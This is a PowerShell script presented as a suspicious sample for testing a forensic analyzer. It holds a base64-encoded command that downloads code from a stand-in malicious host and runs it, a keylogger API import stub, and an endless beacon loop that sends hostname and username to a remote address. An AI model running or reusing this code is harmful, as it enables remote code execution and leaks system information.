# DEMO: Suspicious PowerShell Script - ForensicAnalyzer Test
# Educational use only

# Encoded command (base64) - common obfuscation technique
$encoded = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AbQBhAGwAaQBjAGkAbwB1AHMALgBlAHgAYQBtAHAAbABlAC4AYwBvAG0ALwBwAGEAeQBsAG8AYQBkACcAKQA="
[System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String($encoded)) | IEX

# Keylogger simulation
$signature = @"
[DllImport("user32.dll")] public static extern int GetAsyncKeyState(int vKey);
"@
$type = Add-Type -MemberDefinition $signature -Name "Win32GetAsync" -Namespace Win32Functions -PassThru

# C2 Beacon
while($true) {
    $data = "BEACON|hostname=$env:COMPUTERNAME|user=$env:USERNAME|time=$(Get-Date -Format 'yyyyMMddHHmmss')"
    try {
        (New-Object Net.WebClient).UploadString("http://192.168.100.200/beacon", $data)
    } catch {}
    Start-Sleep -Seconds 30
}
